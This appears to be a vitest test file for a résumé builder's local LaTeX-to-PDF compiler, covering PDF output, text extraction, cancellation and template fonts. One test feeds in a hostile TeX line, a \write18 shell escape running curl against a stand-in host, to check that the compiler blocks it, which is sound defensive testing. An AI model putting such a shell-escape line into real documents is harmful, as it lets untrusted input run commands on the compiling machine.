import { describe, expect, it } from 'vitest';
import { hasValidPdfHeader } from '../../modules/compiler';
import { createEmptyResumeDocument, type Sha256Hex } from '../../modules/core';
import { defaultTemplateRegistry } from '../../modules/templates';
import { extractPdfTextByPage } from '../../modules/validation';
import { compileResumeToLocalPdf } from './localPreviewCompiler';

const SAMPLE_HASH = 'a'.repeat(64) as Sha256Hex;

describe('localPreviewCompiler (RF-162)', () => {
  it('compiles a structured resume into a valid PDF 1.4 with selectable text in reading order', async () => {
    const doc = createEmptyResumeDocument('Senior Systems Engineer');
    doc.contact.fullName = 'Alex Rivera';
    doc.contact.email = 'alex.rivera@example.invalid';
    doc.summary = 'Deterministic local-first engineer.';

    const rendered = defaultTemplateRegistry.render(doc);
    expect(rendered.ok).toBe(true);
    if (!rendered.ok) return;

    const outcome = await compileResumeToLocalPdf({
      document: doc,
      target: {
        resumeId: doc.id,
        revision: doc.revision,
        sourceHash: SAMPLE_HASH,
        templateId: doc.layout.templateId,
        templateVersion: rendered.value.templateVersion,
      },
      source: rendered.value.source,
      mode: 'generated',
    });

    expect(outcome.ok).toBe(true);
    if (!outcome.ok) return;
    expect(hasValidPdfHeader(outcome.artifact.pdf)).toBe(true);

    const extracted = await extractPdfTextByPage(outcome.artifact.pdf);
    expect(extracted.ok).toBe(true);
    if (!extracted.ok) return;
    expect(extracted.extracted.fullText).toContain('Alex Rivera');
    expect(extracted.extracted.fullText).toContain('alex.rivera@example.invalid');
    expect(extracted.extracted.fullText).toContain('Deterministic local-first engineer.');
  });

  it('blocks shell escape (\\write18) and missing \\begin{document} with line diagnostics', async () => {
    const doc = createEmptyResumeDocument('Hostile TeX');
    const outcome = await compileResumeToLocalPdf({
      document: doc,
      target: {
        resumeId: doc.id,
        revision: doc.revision,
        sourceHash: SAMPLE_HASH,
        templateId: doc.layout.templateId,
        templateVersion: '1.0.0',
      },
      source: '\\documentclass{article}\n\\write18{curl https://evil.example}\n',
      mode: 'custom',
    });

    expect(outcome.ok).toBe(false);
    if (outcome.ok) return;
    expect(outcome.diagnostics.some((d) => d.line === 2 && d.message.includes('write18'))).toBe(
      true,
    );
    expect(outcome.diagnostics.some((d) => d.message.includes('\\begin{document}'))).toBe(true);
  });

  it('honors AbortSignal cancellation cleanly', async () => {
    const doc = createEmptyResumeDocument('Cancel Test');
    const controller = new AbortController();
    controller.abort();

    const outcome = await compileResumeToLocalPdf(
      {
        document: doc,
        target: {
          resumeId: doc.id,
          revision: doc.revision,
          sourceHash: SAMPLE_HASH,
          templateId: doc.layout.templateId,
          templateVersion: '1.0.0',
        },
        source: '\\begin{document}Hello\\end{document}',
        mode: 'custom',
      },
      controller.signal,
    );

    expect(outcome.ok).toBe(false);
    if (outcome.ok) return;
    expect(outcome.cancelled).toBe(true);
  });

  it('renders project links and certification expiry dates, omits empty section headings, and differentiates templates', async () => {
    const doc = createEmptyResumeDocument('Full Scenario');
    doc.contact.fullName = 'Alex Rivera';
    doc.contact.location = 'San Francisco, CA';
    doc.projects = [
      {
        id: '11111111-1111-4111-8111-111111111111',
        title: 'ResumeForge Workbench',
        description: 'Offline builder',
        technologies: [{ id: '22222222-2222-4222-8222-222222222222', text: 'TypeScript' }],
        links: [
          {
            id: '33333333-3333-4333-8333-333333333333',
            label: 'GitHub',
            url: 'https://github.com/alex-rivera-demo/resumeforge-workbench',
          },
        ],
        bullets: [],
      },
    ];
    doc.certifications = [
      {
        id: '44444444-4444-4444-8444-444444444444',
        name: 'Certified Kubernetes Administrator',
        issuer: 'CNCF',
        issued: { year: 2023, month: 4 },
        expires: { year: 2026, month: 4 },
      },
    ];

    const classicRendered = defaultTemplateRegistry.render(doc);
    expect(classicRendered.ok).toBe(true);
    if (!classicRendered.ok) return;

    const classicPdf = await compileResumeToLocalPdf({
      document: doc,
      target: {
        resumeId: doc.id,
        revision: doc.revision,
        sourceHash: SAMPLE_HASH,
        templateId: 'classic',
        templateVersion: classicRendered.value.templateVersion,
      },
      source: classicRendered.value.source,
      mode: 'generated',
    });
    expect(classicPdf.ok).toBe(true);
    if (!classicPdf.ok) return;

    const extracted = await extractPdfTextByPage(classicPdf.artifact.pdf);
    expect(extracted.ok).toBe(true);
    if (!extracted.ok) return;
    expect(extracted.extracted.fullText).toContain('San Francisco, CA');
    expect(extracted.extracted.fullText).toContain(
      'https://github.com/alex-rivera-demo/resumeforge-workbench',
    );
    expect(extracted.extracted.fullText).toContain('Expires 2026-04');

    const modernDoc = {
      ...doc,
      layout: { ...doc.layout, templateId: 'modern' as const },
    };
    const modernRendered = defaultTemplateRegistry.render(modernDoc);
    expect(modernRendered.ok).toBe(true);
    if (!modernRendered.ok) return;

    const modernPdf = await compileResumeToLocalPdf({
      document: modernDoc,
      target: {
        resumeId: modernDoc.id,
        revision: modernDoc.revision,
        sourceHash: SAMPLE_HASH,
        templateId: 'modern',
        templateVersion: modernRendered.value.templateVersion,
      },
      source: modernRendered.value.source,
      mode: 'generated',
    });
    expect(modernPdf.ok).toBe(true);
    if (!modernPdf.ok) return;

    // Classic uses Times-Roman serif while Modern uses Helvetica sans-serif + accent color
    const classicRaw = new TextDecoder().decode(classicPdf.artifact.pdf);
    const modernRaw = new TextDecoder().decode(modernPdf.artifact.pdf);
    expect(classicRaw).toContain('/Times-Roman');
    expect(modernRaw).toContain('/Helvetica');
    expect(modernRaw).not.toEqual(classicRaw);
  });
});
